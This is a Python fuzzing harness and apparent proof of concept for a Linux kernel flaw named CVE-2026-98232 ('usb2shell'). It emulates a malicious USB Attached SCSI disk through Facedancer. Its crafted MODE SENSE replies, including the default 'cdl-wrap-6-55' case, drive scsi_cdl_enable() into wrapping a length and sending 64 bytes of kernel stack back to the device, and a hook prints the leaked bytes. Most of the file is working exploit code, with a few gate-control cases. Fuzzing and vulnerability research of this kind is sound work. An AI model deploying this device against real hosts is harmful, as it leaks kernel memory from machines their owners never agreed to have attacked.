#!/usr/bin/env python3
"""UAS + CDL fuzz seed for CVE-2026-98232 (usb2shell).

Why a dedicated seed: the normal MSC fuzz base is BOT (protocol 0x50) and the
kernel's usb-storage glue disables VPD and REPORT SUPPORTED OPCODES, so the
vulnerable scsi_cdl_enable() path is never reached.  This device is a UAS
(protocol 0x62) ATA-claiming disk that satisfies every gate, then mutates the
MODE SENSE length fields and the surrounding protocol fields.

The seed itself ("cdl-wrap-6-55") is the exact crash trigger:
    MODE SENSE(6) page 0x0a/0xf2 -> length 0, block descriptor 55
    -> scsi_cdl_enable() wraps the length, clears buf_data[4], and sends
       64 bytes of stack back in MODE SELECT.

Run: python -m fd21c.runner --port COMx examples/fuzz_uas.py
Env: FD21C_UAS_FUZZ_CASE=<case name>   (default cdl-wrap-6-55)
"""

import dataclasses
import os
import struct
import sys

from facedancer import main

from usb2shell import TAG, Usb2ShellDevice
from usb2shell_uas import ScsiResult

DEFAULT_CASE = "cdl-wrap-6-55"

# Every case satisfies the four prefix gates (SPC-5, VPD 0x89, RSOC CDLP=1,
# MODE SENSE page 0x0a/subpage 0xf2) unless it explicitly disables one, then
# mutates the stage under test.  The *_off / version / cdlp cases are negative
# controls: they must NOT produce a leak.
CASES = {
    # --- safe seed for preflight/enumeration (no CDL path) ---
    "safe": {"version": 0x05},
    # --- crash family: wrap the length and move buf_data out of bounds ---
    "cdl-wrap-6-55": {"bd6": 55},
    "cdl-wrap-6-0": {"bd6": 0},
    "cdl-wrap-6-255": {"bd6": 255},
    "cdl-wrap-10-51": {"bd10": 51},
    "cdl-length-ffff": {"length": 0xFFFF},
    "mode-subpage-05": {"subpage": 0x05},
    # --- gate controls: one prefix condition removed at a time ---
    "inq-version-3": {"version": 0x03},    # scsi_level 4 < SCSI_3
    "inq-version-5": {"version": 0x05},    # scsi_level 6 < SCSI_SPC_5
    "vpd-89-off": {"vpd89": False},        # not an ATA device -> no CDL
    "rsoc-cdlp-0": {"cdlp": 0},            # RSOC supported but no CDL
    "rsoc-unsupported": {"rsoc": False},   # REPORT SUPPORTED OPCODES fails
}

# MODE SENSE(6) block descriptor length in the seed response.
CRAFTED_BD6 = 55


def _mode_sense_wrap(opcode: int, bd: int, length: int | None = None):
    """Build the malicious 64-byte MODE SENSE answer."""

    response = bytearray(64)
    if opcode == 0x1A:                       # MODE SENSE(6): header length 4
        response[0] = length & 0xFF if length is not None else 0
        response[3] = bd & 0xFF
        cursor = 8 + bd
    else:                                    # MODE SENSE(10): header length 8
        if length is not None:
            struct.pack_into(">H", response, 0, length & 0xFFFF)
        struct.pack_into(">H", response, 6, bd & 0xFFFF)
        cursor = 12 + bd
    # Newer 6.12.y short-circuits when the CDL field already holds the
    # requested state; a non-zero byte forces the MODE SELECT.
    if 0 <= cursor < 64:
        response[cursor] = 0x01
    return bytes(response)


def mutate(result: ScsiResult, cdb: bytes, case: str) -> ScsiResult:
    """Apply one fuzz case to an otherwise valid SCSI answer."""

    params = CASES.get(case, {})
    opcode = cdb[0]

    if opcode == 0x12:                       # INQUIRY
        if not cdb[1] & 0x01:
            if "version" in params:
                data = bytearray(result.data)
                if len(data) > 2:
                    data[2] = params["version"]
                    return dataclasses.replace(result, data=bytes(data))
            return result
        page = cdb[2]
        if page == 0x00 and params.get("vpd89") is False:
            # Advertise only page 0x00; the ATA VPD page is gone.
            return dataclasses.replace(result, data=bytes([0x00, 0x00, 0x00, 0x00])
                                       + bytes(max(0, len(result.data) - 4)),
                                       note="INQUIRY EVPD page 0 (0x89 hidden)")
        if page == 0x89 and params.get("vpd89") is False:
            return dataclasses.replace(result, data=bytes([0x89, 0x89, 0x00, 0x00]),
                                       note="INQUIRY EVPD 0x89 disabled")
        return result

    if opcode == 0xA3:                       # REPORT SUPPORTED OPCODES
        if (cdb[1] & 0x1F) != 0x0C:
            return result
        data = bytearray(result.data)
        if len(data) > 1:
            if params.get("rsoc") is False:
                data[1] = 0x00               # command not supported
            elif "cdlp" in params:
                data[1] = 0x03 | ((params["cdlp"] & 0x03) << 3)
            return dataclasses.replace(result, data=bytes(data))
        return result

    if opcode in (0x1A, 0x5A):               # MODE SENSE
        page = cdb[2] & 0x3F
        subpage = cdb[3]
        if page != 0x0A or subpage != 0xF2:
            return result
        if params.get("subpage") == 0x05:
            # Wrong subpage: answer like a benign ATA feature page.
            return ScsiResult(data=bytes(8) if opcode == 0x5A else bytes(4),
                              note="MODE SENSE page 0x0a/0x05 (benign)")
        if "bd6" in params:
            return dataclasses.replace(result,
                                       data=_mode_sense_wrap(0x1A, params["bd6"]),
                                       note=f"CDL wrap bd6={params['bd6']}")
        if "bd10" in params:
            if opcode == 0x1A:
                # MS10-only case: the kernel used MODE SENSE(6), so do not
                # trigger; this keeps the case a true transport-variant probe.
                return ScsiResult(data=bytes(4), note="CDL wrap bd10 (MS6 host)")
            return dataclasses.replace(result,
                                       data=_mode_sense_wrap(0x5A, params["bd10"]),
                                       note=f"CDL wrap bd10={params['bd10']}")
        if "length" in params:
            bd = CRAFTED_BD6
            return dataclasses.replace(result,
                                       data=_mode_sense_wrap(opcode, bd, params["length"]),
                                       note=f"CDL length=0x{params['length']:x}")
        return result

    return result


def uas_fuzz_cases():
    """Case specs consumed by fuzz_model.build_cases(base='uas')."""

    return [
        {"target": "uas_scsi", "field": name, "offset": 0, "width": 0,
         "strategy": "protocol", "mode": name}
        for name in CASES
    ]


def make_uas_fuzz_device(case=None):
    """Build the UAS seed device with per-case SCSI mutation.

    Facedancer's inner-class instantiation is not inherited by subclasses, so
    the verified Usb2ShellDevice is used directly and the two hooks are bound
    on the instance instead of subclassing.
    """

    device = Usb2ShellDevice()
    device.case = case or os.environ.get("FD21C_UAS_FUZZ_CASE", DEFAULT_CASE)
    if device.case not in CASES:
        device.case = DEFAULT_CASE

    base_result = device._scsi_result

    def scsi_result(cdb, dlen):
        return mutate(base_result(cdb, dlen), cdb, device.case)

    base_report = device._report_leak

    def report_leak(leak):
        base_report(leak)
        # Machine-readable hit marker: the fuzz runner treats this as the
        # vulnerability oracle (a non-fatal scan-worker oops never kills the
        # host, so host liveness alone would miss it).
        print(f"[UAS-FUZZ] LEAK case={device.case} hex={leak.payload.hex()}",
              flush=True)

    device._scsi_result = scsi_result
    device._report_leak = report_leak
    return device


def _main():
    device = make_uas_fuzz_device()
    print(f"{TAG} UAS/CDL fuzz seed case={device.case}", flush=True)

    async def announce():
        await device.wait_for_host()

    main(device, announce())


if __name__ == "__main__":
    _main()
